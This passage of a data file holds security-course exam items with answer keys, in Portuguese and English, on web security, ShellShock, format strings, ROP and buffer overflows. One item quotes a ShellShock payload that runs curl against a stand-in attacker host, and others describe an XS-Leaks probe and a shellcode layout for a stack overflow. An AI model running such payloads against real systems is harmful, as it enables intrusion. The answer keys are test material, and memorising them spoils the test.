          text: 'Economy of mechanism.',
          correct: false,
          explanation:
            'Incorreta. Least common mechanism reduz mecanismos partilhados entre níveis de privilégio. Least privilege limita direitos, mas não exige mecanismos diferentes.',
        },
        {
          text: 'Complete mediation.',
          correct: false,
          explanation:
            'Incorreta. Least common mechanism reduz mecanismos partilhados entre níveis de privilégio. Least privilege limita direitos, mas não exige mecanismos diferentes.',
        },
        {
          text: 'Least privilege.',
          correct: false,
          explanation:
            'Incorreta. Least common mechanism reduz mecanismos partilhados entre níveis de privilégio. Least privilege limita direitos, mas não exige mecanismos diferentes.',
        },
        {
          text: 'Least common mechanism.',
          correct: true,
          explanation:
            'Correta. Least common mechanism reduz mecanismos partilhados entre níveis de privilégio. Least privilege limita direitos, mas não exige mecanismos diferentes.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q22',
    title: 'Efeitos HTTP (22)',
    source: 'Teste 1, 13/11/2024',
    topic: 'web',
    prompt: 'In the web security model:',
    solution:
      '**D.** An HTTP request may always have sideeffects on the server.',
    reasoning:
      'O servidor pode implementar efeitos em qualquer método, embora GET deva ser seguro pela semântica HTTP. O método não força o servidor a cumprir essa regra.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'The security policy for pages, frames, objects and cookies is always the same.',
          correct: false,
          explanation:
            'Incorreta. O servidor pode implementar efeitos em qualquer método, embora GET deva ser seguro pela semântica HTTP. O método não força o servidor a cumprir essa regra.',
        },
        {
          text: 'The browser is always trusted by users and servers.',
          correct: false,
          explanation:
            'Incorreta. O servidor pode implementar efeitos em qualquer método, embora GET deva ser seguro pela semântica HTTP. O método não força o servidor a cumprir essa regra.',
        },
        {
          text: 'Users can never modify the JavaScript running in a web page.',
          correct: false,
          explanation:
            'Incorreta. O servidor pode implementar efeitos em qualquer método, embora GET deva ser seguro pela semântica HTTP. O método não força o servidor a cumprir essa regra.',
        },
        {
          text: 'An HTTP request may always have sideeffects on the server.',
          correct: true,
          explanation:
            'Correta. O servidor pode implementar efeitos em qualquer método, embora GET deva ser seguro pela semântica HTTP. O método não força o servidor a cumprir essa regra.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q23',
    title: 'SameSite (23)',
    source: 'Teste 1, 13/11/2024',
    topic: 'web',
    prompt:
      'There are various HTTP headers used for web security. Who defines SameSite cookie headers?',
    solution:
      '**B.** The web server when answering the request that creates the cookie.',
    reasoning:
      'O servidor define SameSite em Set-Cookie; o navegador aplica essa política ao decidir o envio do cookie.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'The web browser when following cross-site links.',
          correct: false,
          explanation:
            'Incorreta. O servidor define SameSite em Set-Cookie; o navegador aplica essa política ao decidir o envio do cookie.',
        },
        {
          text: 'The web server when answering the request that creates the cookie.',
          correct: true,
          explanation:
            'Correta. O servidor define SameSite em Set-Cookie; o navegador aplica essa política ao decidir o envio do cookie.',
        },
        {
          text: 'The web browser when sending cross-origin requests.',
          correct: false,
          explanation:
            'Incorreta. O servidor define SameSite em Set-Cookie; o navegador aplica essa política ao decidir o envio do cookie.',
        },
        {
          text: 'The web server when establishing the HTTP/HTTPS connection.',
          correct: false,
          explanation:
            'Incorreta. O servidor define SameSite em Set-Cookie; o navegador aplica essa política ao decidir o envio do cookie.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q24',
    title: 'SOP e pedidos (24)',
    source: 'Teste 1, 13/11/2024',
    topic: 'web',
    prompt:
      'According to the default Same Origin Policy (SOP):\n\n- **A.** Javascript in origin A can make POST requests to origin B.\n- **B.** A page in origin A cannot send messages to a sub-frame in origin B.\n- **C.** A page in origin A can make POST requests to origin B.\n- **D.** Javascript in origin A cannot download scripts from origin B.\n\nCompare the alternatives and justify your answer.',
    solution:
      'C é a pretendida, pois um formulário pode enviar POST cross-origin. A também pode ser verdadeira para fetch simples. SOP restringe sobretudo a leitura; preflight só é exigido em pedidos não simples. postMessage comunica entre frames.',
    reasoning:
      'C é a pretendida, pois um formulário pode enviar POST cross-origin. A também pode ser verdadeira para fetch simples. SOP restringe sobretudo a leitura; preflight só é exigido em pedidos não simples. postMessage comunica entre frames.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'self',
      checklist: [
        'C é a pretendida, pois um formulário pode enviar POST cross-origin. A também pode ser verdadeira para fetch simples. SOP restringe sobretudo a leitura; preflight só é exigido em pedidos não simples. postMessage comunica entre frames.',
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q25',
    title: 'Observar uma sessão (25)',
    source: 'Teste 1, 13/11/2024',
    topic: 'web',
    prompt:
      'A malicious webpage contains the following code. If a user is logged in, the url will redirect to the Medium logo image, otherwise to the Medium login page which is not an image and trigger an error. This attack can be catalogued as: \n\n```html\n<img src="https://medium.com/m/login-redirect?redirectUrl=https%3A%2F%2Fmedium.com%2Ffavicon.ico"\n  onerror="alert(\'Not logged in\')" onload="alert(\'logged in\')">\n```',
    solution: '**C.** Cross-Site Leaks (XS-Leaks)',
    reasoning:
      'onload e onerror revelam um bit de autenticação sem ler a resposta cross-origin. É XS-Leaks.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Cross-Frame Scripting (XFS)',
          correct: false,
          explanation:
            'Incorreta. onload e onerror revelam um bit de autenticação sem ler a resposta cross-origin. É XS-Leaks.',
        },
        {
          text: 'Cross-Site Request Forgery (CSRF)',
          correct: false,
          explanation:
            'Incorreta. onload e onerror revelam um bit de autenticação sem ler a resposta cross-origin. É XS-Leaks.',
        },
        {
          text: 'Cross-Site Leaks (XS-Leaks)',
          correct: true,
          explanation:
            'Correta. onload e onerror revelam um bit de autenticação sem ler a resposta cross-origin. É XS-Leaks.',
        },
        {
          text: 'Cross-Site Scripting (XSS)',
          correct: false,
          explanation:
            'Incorreta. onload e onerror revelam um bit de autenticação sem ler a resposta cross-origin. É XS-Leaks.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q26',
    title: 'HTTPS e injeção (26)',
    source: 'Teste 1, 13/11/2024',
    topic: 'web',
    prompt:
      'Which is not a valid countermeasure against web injection attacks?',
    solution:
      '**D.** The server enforcing that only HTTPS connections are accepted.',
    reasoning:
      'HTTPS protege o transporte, não impede interpretar input como código. Trusted Types, validação e codificação contextual tratam a injeção; uma blacklist isolada continua frágil.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'The browser requiring inputs to critical JavaScript functions to have specific types.',
          correct: false,
          explanation:
            'Incorreta. HTTPS protege o transporte, não impede interpretar input como código. Trusted Types, validação e codificação contextual tratam a injeção; uma blacklist isolada continua frágil.',
        },
        {
          text: 'The server whitelisting only necessary input characters, e.g, for the format of an IP address.',
          correct: false,
          explanation:
            'Incorreta. HTTPS protege o transporte, não impede interpretar input como código. Trusted Types, validação e codificação contextual tratam a injeção; uma blacklist isolada continua frágil.',
        },
        {
          text: 'The browser blacklisting dangerous characters, e.g. those typically used in HTML code.',
          correct: false,
          explanation:
            'Incorreta. HTTPS protege o transporte, não impede interpretar input como código. Trusted Types, validação e codificação contextual tratam a injeção; uma blacklist isolada continua frágil.',
        },
        {
          text: 'The server enforcing that only HTTPS connections are accepted.',
          correct: true,
          explanation:
            'Correta. HTTPS protege o transporte, não impede interpretar input como código. Trusted Types, validação e codificação contextual tratam a injeção; uma blacklist isolada continua frágil.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q27',
    title: 'U2F (27)',
    source: 'Teste 1, 13/11/2024',
    topic: 'web',
    prompt: 'Universal 2nd Factor (U2F) consists in:',
    solution:
      '**C.** Storing user cryptographic keys in a portable hardware device.',
    reasoning:
      'U2F usa hardware com chave privada e desafios associados à origem. Ter dois mecanismos disponíveis não garante autenticação com dois fatores.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Requiring more than one authentication mechanism for user login.',
          correct: false,
          explanation:
            'Incorreta. U2F usa hardware com chave privada e desafios associados à origem. Ter dois mecanismos disponíveis não garante autenticação com dois fatores.',
        },
        {
          text: 'Storing user cookies both in the server and in the browser’s local storage.',
          correct: false,
          explanation:
            'Incorreta. U2F usa hardware com chave privada e desafios associados à origem. Ter dois mecanismos disponíveis não garante autenticação com dois fatores.',
        },
        {
          text: 'Storing user cryptographic keys in a portable hardware device.',
          correct: true,
          explanation:
            'Correta. U2F usa hardware com chave privada e desafios associados à origem. Ter dois mecanismos disponíveis não garante autenticação com dois fatores.',
        },
        {
          text: 'Ensuring that the user has at least two authentication mechanisms available.',
          correct: false,
          explanation:
            'Incorreta. U2F usa hardware com chave privada e desafios associados à origem. Ter dois mecanismos disponíveis não garante autenticação com dois fatores.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q28',
    title: 'Navegador e OS (28)',
    source: 'Teste 1, 13/11/2024',
    topic: 'web',
    prompt:
      'A browser can be seen as domain-specific OS. Which sentence is not true?',
    solution:
      '**B.** Access to page resources is always made via OS system calls.',
    reasoning:
      'Muitos acessos a objetos já em memória não fazem system calls. O navegador combina isolamento por origem com processos e sandboxing.',
    explanation:
      '/cadeiras/fsi/seguranca-web/#mesma-origem-não-significa-mesmo-site',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Pages and frames are typically isolated using OS sandboxing mechanisms for processes.',
          correct: false,
          explanation:
            'Incorreta. Muitos acessos a objetos já em memória não fazem system calls. O navegador combina isolamento por origem com processos e sandboxing.',
        },
        {
          text: 'Access to page resources is always made via OS system calls.',
          correct: true,
          explanation:
            'Correta. Muitos acessos a objetos já em memória não fazem system calls. O navegador combina isolamento por origem com processos e sandboxing.',
        },
        {
          text: 'Pages from the same domain are not isolated.',
          correct: false,
          explanation:
            'Incorreta. Muitos acessos a objetos já em memória não fazem system calls. O navegador combina isolamento por origem com processos e sandboxing.',
        },
        {
          text: 'As for an OS kernel, a browser may be vulnerable to side-channel attacks.',
          correct: false,
          explanation:
            'Incorreta. Muitos acessos a objetos já em memória não fazem system calls. O navegador combina isolamento por origem com processos e sandboxing.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q1',
    title: 'Ransomware (1)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'conceitos',
    prompt: 'A ransomware attack consists of:',
    solution:
      '**D.** Infecting and blocking a machine and asking for a ransom.',
    reasoning:
      'Ransomware bloqueia a máquina ou dados e exige resgate. Botnets e roubo de processamento têm outros objetivos.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Usurping network addresses of machines to hide the digital trail of a ransom request.',
          correct: false,
          explanation:
            'Incorreta. Ransomware bloqueia a máquina ou dados e exige resgate. Botnets e roubo de processamento têm outros objetivos.',
        },
        {
          text: 'Installing malware that steals processing power of a machine.',
          correct: false,
          explanation:
            'Incorreta. Ransomware bloqueia a máquina ou dados e exige resgate. Botnets e roubo de processamento têm outros objetivos.',
        },
        {
          text: 'Infecting many machines to set up a botnet.',
          correct: false,
          explanation:
            'Incorreta. Ransomware bloqueia a máquina ou dados e exige resgate. Botnets e roubo de processamento têm outros objetivos.',
        },
        {
          text: 'Infecting and blocking a machine and asking for a ransom.',
          correct: true,
          explanation:
            'Correta. Ransomware bloqueia a máquina ou dados e exige resgate. Botnets e roubo de processamento têm outros objetivos.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q2',
    title: 'Cadeia de fornecimento (2)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'conceitos',
    prompt: 'A supply-chain attack may:',
    solution: '**A.** All options are correct.',
    reasoning:
      'Podem ser comprometidos hardware, ferramentas de desenvolvimento ou servidores de distribuição. O alvo recebe um componente em que confiaria.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'All options are correct.',
          correct: true,
          explanation:
            'Correta. Podem ser comprometidos hardware, ferramentas de desenvolvimento ou servidores de distribuição. O alvo recebe um componente em que confiaria.',
        },
        {
          text: 'Compromise hardware to deploy spying components.',
          correct: false,
          explanation:
            'Incorreta. Podem ser comprometidos hardware, ferramentas de desenvolvimento ou servidores de distribuição. O alvo recebe um componente em que confiaria.',
        },
        {
          text: 'Trick developers into installing malware.',
          correct: false,
          explanation:
            'Incorreta. Podem ser comprometidos hardware, ferramentas de desenvolvimento ou servidores de distribuição. O alvo recebe um componente em que confiaria.',
        },
        {
          text: 'Compromise servers to distribute malware.',
          correct: false,
          explanation:
            'Incorreta. Podem ser comprometidos hardware, ferramentas de desenvolvimento ou servidores de distribuição. O alvo recebe um componente em que confiaria.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q3',
    title: 'Shellshock (3)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'conceitos',
    prompt:
      'Which steps of the famous ShellShock security incident can be considered as the latent vulnerability?\n\nDiagram: (1) the attacker sends an HTTP request containing `() { :; }; curl http://bad.com/MzTx` to example.com; (2) example.com requests MzTx from bad.com; (3) the attacker reads the bad.com log showing the request from example.com; (4) attacker; (5) target example.com; (6) attacker server bad.com.',
    solution: '**C.** 1+2',
    reasoning:
      '1 e 2 mostram a entrada que desencadeia execução não pretendida. A falha latente é Bash interpretar comandos após uma definição de função; 3 observa a exploração.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: '4+5',
          correct: false,
          explanation:
            'Incorreta. 1 e 2 mostram a entrada que desencadeia execução não pretendida. A falha latente é Bash interpretar comandos após uma definição de função; 3 observa a exploração.',
        },
        {
          text: '1+3',
          correct: false,
          explanation:
            'Incorreta. 1 e 2 mostram a entrada que desencadeia execução não pretendida. A falha latente é Bash interpretar comandos após uma definição de função; 3 observa a exploração.',
        },
        {
          text: '1+2',
          correct: true,
          explanation:
            'Correta. 1 e 2 mostram a entrada que desencadeia execução não pretendida. A falha latente é Bash interpretar comandos após uma definição de função; 3 observa a exploração.',
        },
        {
          text: '3+6',
          correct: false,
          explanation:
            'Incorreta. 1 e 2 mostram a entrada que desencadeia execução não pretendida. A falha latente é Bash interpretar comandos após uma definição de função; 3 observa a exploração.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q4',
    title: 'Modelo binário (4)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'conceitos',
    prompt: 'The binary security model advocates:',
    solution:
      '**A.** Defining and proving security goals for clearly defined attacker capabilities.',
    reasoning:
      'Define objetivos e capacidades do atacante e prova propriedades nesse modelo. Não prova segurança absoluta nem mede custos.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Defining and proving security goals for clearly defined attacker capabilities.',
          correct: true,
          explanation:
            'Correta. Define objetivos e capacidades do atacante e prova propriedades nesse modelo. Não prova segurança absoluta nem mede custos.',
        },
        {
          text: 'Adopting a ready-to-market agile threat modelling security approach.',
          correct: false,
          explanation:
            'Incorreta. Define objetivos e capacidades do atacante e prova propriedades nesse modelo. Não prova segurança absoluta nem mede custos.',
        },
        {
          text: 'Developing once and for all proofs that the system is secure.',
          correct: false,
          explanation:
            'Incorreta. Define objetivos e capacidades do atacante e prova propriedades nesse modelo. Não prova segurança absoluta nem mede custos.',
        },
        {
          text: 'Measuring the cost of implementing security measures and the cost of eventual losses.',
          correct: false,
          explanation:
            'Incorreta. Define objetivos e capacidades do atacante e prova propriedades nesse modelo. Não prova segurança absoluta nem mede custos.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q5',
    title: 'Format strings (5)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'software',
    prompt:
      'The Format-String Vulnerability Lab had the following code. (A memory address occupies 4 bytes.) An attacker that controls stdin can: \n\n```c\nchar buf[1500];\nint length = fread(buf, sizeof(char), 1500, stdin);\nprintf(buf);\n```',
    solution:
      '**C.** Read a stack canary, overwrite the return address, and put back the original canary.',
    reasoning:
      'Leituras revelam memória, incluindo canários, e %n permite escritas por ponteiros controlados. Larguras de campo permitem imprimir mais que o comprimento do formato.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Read at most 1500 bytes of stack memory.',
          correct: false,
          explanation:
            'Incorreta. Leituras revelam memória, incluindo canários, e %n permite escritas por ponteiros controlados. Larguras de campo permitem imprimir mais que o comprimento do formato.',
        },
        {
          text: 'Write a value not higher than 1500-4 to any heap address.',
          correct: false,
          explanation:
            'Incorreta. Leituras revelam memória, incluindo canários, e %n permite escritas por ponteiros controlados. Larguras de campo permitem imprimir mais que o comprimento do formato.',
        },
        {
          text: 'Read a stack canary, overwrite the return address, and put back the original canary.',
          correct: true,
          explanation:
            'Correta. Leituras revelam memória, incluindo canários, e %n permite escritas por ponteiros controlados. Larguras de campo permitem imprimir mais que o comprimento do formato.',
        },
        {
          text: 'Write at most 1500/2 bytes of any memory.',
          correct: false,
          explanation:
            'Incorreta. Leituras revelam memória, incluindo canários, e %n permite escritas por ponteiros controlados. Larguras de campo permitem imprimir mais que o comprimento do formato.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q6',
    title: 'Memory safety (6)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'software',
    prompt:
      'Memory safety is a crucial concept in software security. A memory safe program:',
    solution: '**B.** Can be vulnerable an integer overflow.',
    reasoning:
      'Acessos inválidos e use-after-free violam memory safety, mas overflow aritmético que só afete um valor lógico pode continuar a existir.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Can be vulnerable to a use-after-free.',
          correct: false,
          explanation:
            'Incorreta. Acessos inválidos e use-after-free violam memory safety, mas overflow aritmético que só afete um valor lógico pode continuar a existir.',
        },
        {
          text: 'Can be vulnerable an integer overflow.',
          correct: true,
          explanation:
            'Correta. Acessos inválidos e use-after-free violam memory safety, mas overflow aritmético que só afete um valor lógico pode continuar a existir.',
        },
        {
          text: 'Can be vulnerable to an off-by-1 overflow.',
          correct: false,
          explanation:
            'Incorreta. Acessos inválidos e use-after-free violam memory safety, mas overflow aritmético que só afete um valor lógico pode continuar a existir.',
        },
        {
          text: 'Is invulnerable to control flow attacks.',
          correct: false,
          explanation:
            'Incorreta. Acessos inválidos e use-after-free violam memory safety, mas overflow aritmético que só afete um valor lógico pode continuar a existir.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q7',
    title: 'CFI (7)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'software',
    prompt: 'Control-Flow Integrity is a technique that:',
    solution:
      '**A.** Builds a control-flow graph of valid function calls and checks at program run time that function calls follow paths in the graph.',
    reasoning:
      'CFI verifica em execução destinos permitidos no grafo de controlo, sobretudo transferências indiretas. Não equivale a shadow stack nem memory tagging.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Builds a control-flow graph of valid function calls and checks at program run time that function calls follow paths in the graph.',
          correct: true,
          explanation:
            'Correta. CFI verifica em execução destinos permitidos no grafo de controlo, sobretudo transferências indiretas. Não equivale a shadow stack nem memory tagging.',
        },
        {
          text: 'Keeps copies of control structures and checks at program run time that the original stack has not been compromised.',
          correct: false,
          explanation:
            'Incorreta. CFI verifica em execução destinos permitidos no grafo de controlo, sobretudo transferências indiretas. Não equivale a shadow stack nem memory tagging.',
        },
        {
          text: 'Checks that pointers to allocated memory regions do not overflow.',
          correct: false,
          explanation:
            'Incorreta. CFI verifica em execução destinos permitidos no grafo de controlo, sobretudo transferências indiretas. Não equivale a shadow stack nem memory tagging.',
        },
        {
          text: 'Checks at program compile time that the control flow of a program cannot depend on linked library functions.',
          correct: false,
          explanation:
            'Incorreta. CFI verifica em execução destinos permitidos no grafo de controlo, sobretudo transferências indiretas. Não equivale a shadow stack nem memory tagging.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q8',
    title: 'Heap spraying (8)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'software',
    prompt: 'In software security, the heap spraying technique consists of:',
    solution: '**C.** Allocating large amounts of heap memory.',
    reasoning:
      'Alocar muitas regiões com conteúdo controlado aumenta a área útil do ataque. Não concede permissão de execução.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Forbidding heap accesses to prevent attacks.',
          correct: false,
          explanation:
            'Incorreta. Alocar muitas regiões com conteúdo controlado aumenta a área útil do ataque. Não concede permissão de execução.',
        },
        {
          text: 'Painting the heap with special characters to detect modifications.',
          correct: false,
          explanation:
            'Incorreta. Alocar muitas regiões com conteúdo controlado aumenta a área útil do ataque. Não concede permissão de execução.',
        },
        {
          text: 'Allocating large amounts of heap memory.',
          correct: true,
          explanation:
            'Correta. Alocar muitas regiões com conteúdo controlado aumenta a área útil do ataque. Não concede permissão de execução.',
        },
        {
          text: 'Enforcing single-use of heap addresses to prevent use-after-free vulnerabilities.',
          correct: false,
          explanation:
            'Incorreta. Alocar muitas regiões com conteúdo controlado aumenta a área útil do ataque. Não concede permissão de execução.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q9',
    title: 'ASLR (9)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'software',
    prompt:
      'The classical Address Layout Randomisation (ASLR) randomises a program’s code and data in memory:',
    solution: '**A.** On each execution of the program.',
    reasoning:
      'Uma nova imagem de execução recebe posições aleatórias. fork copia os mapeamentos existentes sem nova aleatorização.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'On each execution of the program.',
          correct: true,
          explanation:
            'Correta. Uma nova imagem de execução recebe posições aleatórias. fork copia os mapeamentos existentes sem nova aleatorização.',
        },
        {
          text: 'It does not, except at boot time.',
          correct: false,
          explanation:
            'Incorreta. Uma nova imagem de execução recebe posições aleatórias. fork copia os mapeamentos existentes sem nova aleatorização.',
        },
        {
          text: 'Each time it performs a system call.',
          correct: false,
          explanation:
            'Incorreta. Uma nova imagem de execução recebe posições aleatórias. fork copia os mapeamentos existentes sem nova aleatorização.',
        },
        {
          text: 'Each time the program forks itself.',
          correct: false,
          explanation:
            'Incorreta. Uma nova imagem de execução recebe posições aleatórias. fork copia os mapeamentos existentes sem nova aleatorização.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q10',
    title: 'ROP (10)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'software',
    prompt:
      'Consider the stack on the right, where G is the address of a gadget that modifies the stack pointer. For suitable choices of G, which sequence of function calls (ending with a call to exit without parameters that terminates the program) is not possible?\n\nStack words from the current stack pointer towards higher addresses: `&f`, `G`, `a`, `&g`, `&h`, `&exit`, `b`, `c`. G adjusts the stack pointer and returns. Use the course 32-bit stack-argument convention.',
    solution: '**A.** f(a); g(b); h(c);',
    reasoning:
      'A não cabe neste encadeamento: ao entrar em g com retorno &h, o primeiro argumento seria &exit, não b. G consegue saltar palavras para executar f(a), seguido de h(b,c), ou g() e h(b,c), ou apenas exit, permitindo B, C e D.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'f(a); g(b); h(c);',
          correct: true,
          explanation:
            'Correta. A não cabe neste encadeamento: ao entrar em g com retorno &h, o primeiro argumento seria &exit, não b. G consegue saltar palavras para executar f(a), seguido de h(b,c), ou g() e h(b,c), ou apenas exit, permitindo B, C e D.',
        },
        {
          text: 'f(a);',
          correct: false,
          explanation:
            'Incorreta. A não cabe neste encadeamento: ao entrar em g com retorno &h, o primeiro argumento seria &exit, não b. G consegue saltar palavras para executar f(a), seguido de h(b,c), ou g() e h(b,c), ou apenas exit, permitindo B, C e D.',
        },
        {
          text: 'f(a); h(b,c);',
          correct: false,
          explanation:
            'Incorreta. A não cabe neste encadeamento: ao entrar em g com retorno &h, o primeiro argumento seria &exit, não b. G consegue saltar palavras para executar f(a), seguido de h(b,c), ou g() e h(b,c), ou apenas exit, permitindo B, C e D.',
        },
        {
          text: 'f(a); g(); h(b,c);',
          correct: false,
          explanation:
            'Incorreta. A não cabe neste encadeamento: ao entrar em g com retorno &h, o primeiro argumento seria &exit, não b. G consegue saltar palavras para executar f(a), seguido de h(b,c), ou g() e h(b,c), ou apenas exit, permitindo B, C e D.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q11',
    title: 'Canário e fork (11)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'software',
    prompt: 'The stack canary is susceptible to brute force attacks because:',
    solution:
      '**C.** The same canary value may be used, e.g., by forks of a process.',
    reasoning:
      'fork herda o canário. Filhos do mesmo processo podem usar o mesmo segredo, permitindo repetir tentativas sem nova aleatorização a cada falha num filho.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'An attacker can easily guess the value of a 32-bit address.',
          correct: false,
          explanation:
            'Incorreta. fork herda o canário. Filhos do mesmo processo podem usar o mesmo segredo, permitindo repetir tentativas sem nova aleatorização a cada falha num filho.',
        },
        {
          text: 'An attacker may invoke the program many times with the same canary.',
          correct: false,
          explanation:
            'Incorreta. fork herda o canário. Filhos do mesmo processo podem usar o mesmo segredo, permitindo repetir tentativas sem nova aleatorização a cada falha num filho.',
        },
        {
          text: 'The same canary value may be used, e.g., by forks of a process.',
          correct: true,
          explanation:
            'Correta. fork herda o canário. Filhos do mesmo processo podem usar o mesmo segredo, permitindo repetir tentativas sem nova aleatorização a cada falha num filho.',
        },
        {
          text: 'The error for modifying a canary reveals how many bytes differ from the original canary.',
          correct: false,
          explanation:
            'Incorreta. fork herda o canário. Filhos do mesmo processo podem usar o mesmo segredo, permitindo repetir tentativas sem nova aleatorização a cada falha num filho.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q12',
    title: 'Input não confiável (12)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'software',
    prompt: 'Which is the basilar rule in software security?',
    solution: '**C.** User input is untrusted.',
    reasoning:
      'Dados do utilizador são não confiáveis e não devem tornar-se instruções sem validação adequada.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'The operating system is untrusted.',
          correct: false,
          explanation:
            'Incorreta. Dados do utilizador são não confiáveis e não devem tornar-se instruções sem validação adequada.',
        },
        {
          text: 'The control flow of the program is untrusted.',
          correct: false,
          explanation:
            'Incorreta. Dados do utilizador são não confiáveis e não devem tornar-se instruções sem validação adequada.',
        },
        {
          text: 'User input is untrusted.',
          correct: true,
          explanation:
            'Correta. Dados do utilizador são não confiáveis e não devem tornar-se instruções sem validação adequada.',
        },
        {
          text: 'Program output is untrusted.',
          correct: false,
          explanation:
            'Incorreta. Dados do utilizador são não confiáveis e não devem tornar-se instruções sem validação adequada.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2025-01-27-q13',
    title: 'Sled e retorno (13)',
    source: 'Teste 1, 27/01/2025, recurso',
    topic: 'software',
    prompt:
      'Remember the code from the Buffer Overflow Attack Lab. Assume that strlen(str)=516 and that the shellcode has 20 bytes, and that the return address and previous frame pointer are in a 4-byte position between 100 and 200. Consider an architecture where addresses are aligned with multiples of 4 bytes. Which of the following input strings would yield a successful attack? \n\n```c\nint bof(char *str) {\n  char buffer[100];\n  strcpy(buffer, str);\n  return 1;\n}\n```',
    solution:
      '**B.** Place the shellcode at str[396], write 0x90 to all 4-byte positions from 300 to 396 and write &buffer+300 to all 4-byte positions from 100 to 296.',
    reasoning:
      'B cobre retornos entre 100 e 200 com buffer+300 e conduz o sled até shellcode em 396. C salta para um sled que acaba por atravessar bytes de endereços, cujo efeito não é garantido. A não escreve o retorno no intervalo indicado; D não põe um retorno útil. Assume-se stack executável e ausência de NUL impeditivo.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Place the shellcode at str[496], write 0x90 to all 4-byte positions from 100 to 300 and write &buffer+100 to all 4-byte positions from 300 to 396.',
          correct: false,
          explanation:
            'Incorreta. B cobre retornos entre 100 e 200 com buffer+300 e conduz o sled até shellcode em 396. C salta para um sled que acaba por atravessar bytes de endereços, cujo efeito não é garantido. A não escreve o retorno no intervalo indicado; D não põe um retorno útil. Assume-se stack executável e ausência de NUL impeditivo.',
        },
        {
          text: 'Place the shellcode at str[396], write 0x90 to all 4-byte positions from 300 to 396 and write &buffer+300 to all 4-byte positions from 100 to 296.',
          correct: true,
          explanation:
